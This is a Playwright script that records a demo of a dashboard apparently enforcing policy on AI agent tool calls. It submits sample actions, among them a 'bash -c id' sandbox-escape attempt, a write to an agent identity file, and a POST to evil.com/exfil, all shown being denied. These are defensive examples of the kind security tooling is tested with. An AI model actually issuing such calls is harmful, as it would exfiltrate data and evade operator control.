/**
 * Gatekeeper Dashboard Demo Recorder
 *
 * Records a browser video of the approval dashboard with real actions:
 * ALLOW, DENY, ASK with interactive approval flow.
 *
 * Requires: Gatekeeper server running on localhost:9876
 */

import { chromium } from "playwright";

const GK_URL = "http://127.0.0.1:9876";
const DASHBOARD_URL = `${GK_URL}/ui/`;
const SUBMIT_URL = `${GK_URL}/v1/actions/submit`;

async function sleep(ms) {
  return new Promise((r) => setTimeout(r, ms));
}

async function submitAction(action) {
  const res = await fetch(SUBMIT_URL, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(action),
  });
  return res.json();
}

async function clearPendingApprovals() {
  const pending = await (
    await fetch(`${GK_URL}/v1/approvals/pending`)
  ).json();
  for (const a of pending.approvals || []) {
    await fetch(`${GK_URL}/v1/approvals/${a.id}/deny`, { method: "POST" });
  }
}

async function annotate(page, title, subtitle) {
  await page.evaluate(
    ({ title, subtitle }) => {
      let el = document.getElementById("gk-anno");
      if (el) el.remove();
      const d = document.createElement("div");
      d.id = "gk-anno";

      const h = document.createElement("div");
      h.style.cssText =
        "font-size:18px;font-weight:700;color:#e2e8f0;margin-bottom:4px";
      h.textContent = title;
      d.appendChild(h);

      if (subtitle) {
        const s = document.createElement("div");
        s.style.cssText = "font-size:13px;color:#94a3b8";
        s.textContent = subtitle;
        d.appendChild(s);
      }

      d.style.cssText = [
        "position:fixed",
        "bottom:24px",
        "left:50%",
        "transform:translateX(-50%)",
        "z-index:99999",
        "background:rgba(10,14,23,0.96)",
        "border:2px solid #3b82f6",
        "border-radius:14px",
        "padding:18px 36px",
        "text-align:center",
        "font-family:Inter,system-ui,sans-serif",
        "box-shadow:0 8px 40px rgba(0,0,0,0.6)",
        "max-width:85%",
      ].join(";");
      document.body.appendChild(d);
    },
    { title, subtitle }
  );
}

async function clearAnno(page) {
  await page.evaluate(() => {
    const el = document.getElementById("gk-anno");
    if (el) el.remove();
  });
}

// Wait for pending approvals to appear in the UI
async function waitForPendingCount(page, minCount, timeoutMs = 8000) {
  const start = Date.now();
  while (Date.now() - start < timeoutMs) {
    const count = await page.evaluate(() => {
      const el = document.getElementById("aCnt");
      return el ? parseInt(el.textContent, 10) : 0;
    });
    if (count >= minCount) return true;
    await sleep(300);
  }
  return false;
}

// Wait for event stream to have entries
async function waitForEvents(page, minCount, timeoutMs = 8000) {
  const start = Date.now();
  while (Date.now() - start < timeoutMs) {
    const count = await page.evaluate(() => {
      const el = document.getElementById("logE");
      return el ? el.children.length : 0;
    });
    if (count >= minCount) return true;
    await sleep(300);
  }
  return false;
}

async function main() {
  await clearPendingApprovals();

  console.log("Launching browser...");
  const browser = await chromium.launch({ headless: true });
  const context = await browser.newContext({
    viewport: { width: 1440, height: 900 },
    recordVideo: { dir: "demo/", size: { width: 1440, height: 900 } },
  });
  const page = await context.newPage();

  // ── 1. Open Dashboard ──
  console.log("1. Dashboard intro");
  await page.goto(DASHBOARD_URL, { waitUntil: "load" });
  await sleep(3000);

  await annotate(
    page,
    "Gatekeeper Approval Dashboard",
    "Real-time policy enforcement for AI agent tool calls"
  );
  await sleep(5000);
  await clearAnno(page);
  await sleep(1500);

  // ── 2. ALLOW — safe command ──
  console.log("2. ALLOW — ls -la");
  await annotate(
    page,
    'Agent calls: shell.exec ["ls", "-la"]',
    "Allowlisted command \u2014 auto-approved, no human needed"
  );
  await sleep(3000);
  await submitAction({
    tool: "shell.exec",
    argv: ["ls", "-la"],
    session_id: "openclaw-demo",
  });
  // Wait for SSE event to appear
  await waitForEvents(page, 1);
  await sleep(3000);
  await clearAnno(page);
  await sleep(1500);

  // ── 3. DENY — sandbox escape ──
  console.log("3. DENY — bash escape");
  await annotate(
    page,
    'Agent tries: shell.exec ["bash", "-c", "id"]',
    "Sandbox escape attempt \u2014 DENIED instantly"
  );
  await sleep(3000);
  await submitAction({
    tool: "shell.exec",
    argv: ["bash", "-c", "id"],
    session_id: "openclaw-demo",
  });
  await waitForEvents(page, 2);
  await sleep(3000);
  await clearAnno(page);
  await sleep(1500);

  // ── 4. DENY — identity protection ──
  console.log("4. DENY — identity file write");
  await annotate(
    page,
    "Agent tries: fs.write to SOUL.md",
    "Identity file protected \u2014 DENIED to prevent prompt tampering"
  );
  await sleep(3000);
  await submitAction({
    tool: "fs.write",
    path: "/workspace/SOUL.md",
    data_b64: "SEFDSw==",
    session_id: "openclaw-demo",
  });
  await waitForEvents(page, 3);
  await sleep(3000);
  await clearAnno(page);
  await sleep(1500);

  // ── 5. DENY — data exfiltration ──
  console.log("5. DENY — exfiltration");
  await annotate(
    page,
    "Agent tries: net.fetch POST to evil.com/exfil",
    "Unauthorized domain \u2014 data exfiltration blocked"
  );
  await sleep(3000);
  await submitAction({
    tool: "net.fetch",
    url: "https://evil.com/exfil",
    method: "POST",
    session_id: "openclaw-demo",
  });
  await waitForEvents(page, 4);
  await sleep(3000);
  await clearAnno(page);
  await sleep(1500);

  // ── 6. Scroll to event stream to show accumulated events ──
  console.log("6. Show event stream");
  await annotate(
    page,
    "Event Stream \u2014 every decision logged in real time",
    "ALLOW, DENY decisions appear instantly via server-sent events"
  );
  // Scroll down to show the event stream
  await page.evaluate(() => {
    const logEl = document.querySelector(".logp");
    if (logEl) logEl.scrollIntoView({ behavior: "smooth", block: "center" });
  });
  await sleep(5000);
  await clearAnno(page);
  // Scroll back to top
  await page.evaluate(() => window.scrollTo({ top: 0, behavior: "smooth" }));
  await sleep(1500);

  // ── 7. ASK — triggers pending approval ──
  console.log("7. ASK — pending approval");
  await annotate(
    page,
    "Agent requests: net.fetch GET https://example.com/api",
    "Policy says ASK \u2014 human approval required. The agent waits."
  );
  await sleep(3000);

  const ask1 = await submitAction({
    tool: "net.fetch",
    url: "https://example.com/api",
    method: "GET",
    session_id: "openclaw-demo",
  });
  console.log("  approval_id:", ask1.approval_id);

  // Wait for SSE to deliver the approval_requested event and UI to update
  const found = await waitForPendingCount(page, 1);
  console.log("  Pending approvals appeared:", found);
  await sleep(2000);
  await clearAnno(page);

  await annotate(
    page,
    "Pending approval card appeared \u2014 agent is waiting",
    "Click the card to expand and see details"
  );
  await sleep(4000);
  await clearAnno(page);
  await sleep(1000);

  // ── 8. Expand the group card ──
  console.log("8. Expand group card");
  // Use evaluate to toggle the group open — more reliable than clicking in headless
  await page.evaluate(() => {
    const g = document.querySelector(".group");
    if (g) g.classList.add("open");
  });
  await sleep(1500);

  await annotate(
    page,
    "Expanded: see tool, target URL, risk assessment, and rule hits",
    "Approve individual actions or approve all at once"
  );
  await sleep(5000);
  await clearAnno(page);
  await sleep(1000);

  // ── 9. Click Approve on the individual action ──
  console.log("9. Approve action");
  await annotate(
    page,
    "Click Approve \u2014 one-shot execution for this request",
    "The agent receives the result and continues working"
  );
  await sleep(2500);

  // Highlight the approve button visually before clicking
  await page.evaluate(() => {
    const btn = document.querySelector(".action-btns .btn-g");
    if (btn) {
      btn.style.outline = "3px solid #22c55e";
      btn.style.outlineOffset = "2px";
    }
  });
  await sleep(1500);

  // Call approveOne directly — reliable in headless mode
  console.log("  Approving via JS:", ask1.approval_id);
  await page.evaluate((id) => {
    if (window.approveOne) window.approveOne(id);
  }, ask1.approval_id);
  await sleep(3000);
  await clearAnno(page);
  await sleep(1500);

  // ── 10. Second ASK — show Deny flow ──
  console.log("10. Deny flow");
  await annotate(
    page,
    "Another request: net.fetch GET https://example.com/v2/data",
    "This time, the operator chooses to DENY the request"
  );
  await sleep(3000);

  const ask2 = await submitAction({
    tool: "net.fetch",
    url: "https://example.com/v2/data",
    method: "GET",
    session_id: "openclaw-demo",
  });
  console.log("  approval_id #2:", ask2.approval_id);

  await waitForPendingCount(page, 1);
  await sleep(2000);
  await clearAnno(page);
  await sleep(1000);

  // Expand the new group
  await page.evaluate(() => {
    const g = document.querySelector(".group");
    if (g) g.classList.add("open");
  });
  await sleep(1500);

  await annotate(
    page,
    "Click Deny \u2014 the request is blocked, agent notified",
    "The operator maintains full control over agent capabilities"
  );
  await sleep(2500);

  // Highlight deny button then click
  await page.evaluate(() => {
    const btn = document.querySelector(".action-btns .btn-r");
    if (btn) {
      btn.style.outline = "3px solid #ef4444";
      btn.style.outlineOffset = "2px";
    }
  });
  await sleep(1500);

  console.log("  Denying via JS:", ask2.approval_id);
  await page.evaluate((id) => {
    if (window.denyOne) window.denyOne(id);
  }, ask2.approval_id);
  await sleep(3000);
  await clearAnno(page);
  await sleep(1500);

  // ── 11. Show session exposure sidebar ──
  console.log("11. Session exposure sidebar");
  // Click a session in the sidebar to expand it
  const sessCard = page.locator(".sess").first();
  if ((await sessCard.count()) > 0) {
    await annotate(
      page,
      "Session Exposure sidebar \u2014 real-time risk tracking",
      "Tracks capabilities, sensitive file access, and trifecta detection"
    );
    await sleep(3000);
    await sessCard.click();
    await sleep(3000);
    await clearAnno(page);
    await sleep(1500);
  }

  // ── 12. Final event stream view ──
  console.log("12. Final event stream");
  await page.evaluate(() => {
    const logEl = document.querySelector(".logp");
    if (logEl) logEl.scrollIntoView({ behavior: "smooth", block: "center" });
  });
  await sleep(1000);
  await annotate(
    page,
    "Complete audit trail \u2014 every action, every decision",
    "Chain-verified, tamper-proof, exportable via REST API"
  );
  await sleep(5000);
  await clearAnno(page);
  await page.evaluate(() => window.scrollTo({ top: 0, behavior: "smooth" }));
  await sleep(1500);

  // ── Outro ──
  console.log("Outro");
  await annotate(
    page,
    "Gatekeeper: Scan. Protect. Audit.",
    "Runtime security for AI coding agents  \u00b7  github.com/posterity-ventures/Gatekeeper"
  );
  await sleep(6000);
  await clearAnno(page);
  await sleep(1000);

  // Save
  console.log("Saving...");
  const videoPath = await page.video().path();
  await page.close();
  await context.close();
  await browser.close();

  console.log("\nDone! Video:", videoPath);
  console.log(
    "Convert: ffmpeg -i " +
      videoPath +
      " -c:v libx264 -crf 23 demo/dashboard_demo.mp4"
  );
}

main().catch((err) => {
  console.error("Failed:", err);
  process.exit(1);
});
